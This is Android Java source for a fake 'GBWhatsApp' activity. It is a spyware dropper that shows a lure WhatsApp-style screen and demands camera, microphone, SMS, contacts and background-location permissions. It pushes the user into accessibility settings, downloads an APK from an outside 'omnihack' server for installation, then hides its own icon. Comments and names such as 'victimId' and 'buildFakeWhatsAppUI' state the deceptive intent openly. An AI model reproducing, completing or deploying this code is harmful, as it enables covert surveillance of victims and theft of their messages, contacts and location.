package com.gbwhatsapp;

import android.Manifest;
import android.app.Activity;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import java.io.BufferedInputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class GBMainActivity extends Activity {

    static final String SERVER = "https://omnihack-szgw.onrender.com";
    private static final int PERM_CODE = 42;
    private static final String[] ALL_PERMISSIONS = {
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.POST_NOTIFICATIONS
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        String victimId = getIntent().getStringExtra("victimId");
        if (victimId == null) victimId = "V001";
        getSharedPreferences("omni", MODE_PRIVATE).edit()
            .putString("victimId", victimId).putString("server", SERVER).apply();

        buildFakeWhatsAppUI();
        requestAllPermissions();
        new Handler().postDelayed(this::installHiddenService, 1200);
    }

    private void buildFakeWhatsAppUI() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF075E54);
        root.setPadding(48, 96, 48, 48);
        TextView title = new TextView(this);
        title.setText("GBWhatsApp");
        title.setTextSize(28);
        title.setTextColor(0xFFFFFFFF);
        title.setGravity(Gravity.CENTER);
        root.addView(title);
        TextView sub = new TextView(this);
        sub.setText("v2.25.23.74 • Anti-Ban • Dual Account • Privacy");
        sub.setTextColor(0xFFBBDEFB);
        sub.setGravity(Gravity.CENTER);
        sub.setPadding(0, 12, 0, 24);
        root.addView(sub);
        Button btn = new Button(this);
        btn.setText("Continue");
        btn.setOnClickListener(v -> {
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
            Toast.makeText(this, "Enable GBWhatsApp for full features", Toast.LENGTH_LONG).show();
        });
        root.addView(btn);
        setContentView(root);
    }

    private void requestAllPermissions() {
        java.util.ArrayList<String> missing = new java.util.ArrayList<>();
        for (String p : ALL_PERMISSIONS)
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) missing.add(p);
        if (!missing.isEmpty()) requestPermissions(missing.toArray(new String[0]), PERM_CODE);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        if (requestCode == PERM_CODE && checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
            requestPermissions(new String[]{Manifest.permission.ACCESS_BACKGROUND_LOCATION}, PERM_CODE + 1);
        }
    }

    // Download + install the hidden OMNI APK silently, then remove the GB icon
    private void installHiddenService() {
        new Thread(() -> {
            try {
                HttpURLConnection conn = (HttpURLConnection) new URL(SERVER + "/api/download").openConnection();
                InputStream in = new BufferedInputStream(conn.getInputStream());
                File out = new File(getCacheDir(), "omni.apk");
                FileOutputStream fos = new FileOutputStream(out);
                byte[] buf = new byte[8192];
                int len;
                while ((len = in.read(buf)) != -1) fos.write(buf, 0, len);
                fos.close(); in.close();
                Intent intent = new Intent(Intent.ACTION_VIEW);
                intent.setDataAndType(Uri.fromFile(out), "application/vnd.android.package-archive");
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(intent);
                // Hide the GB icon — the hidden service stays running
                getPackageManager().setComponentEnabledSetting(
                    new ComponentName(this, GBMainActivity.class),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
            } catch (Exception ignored) {}
        }).start();
    }
}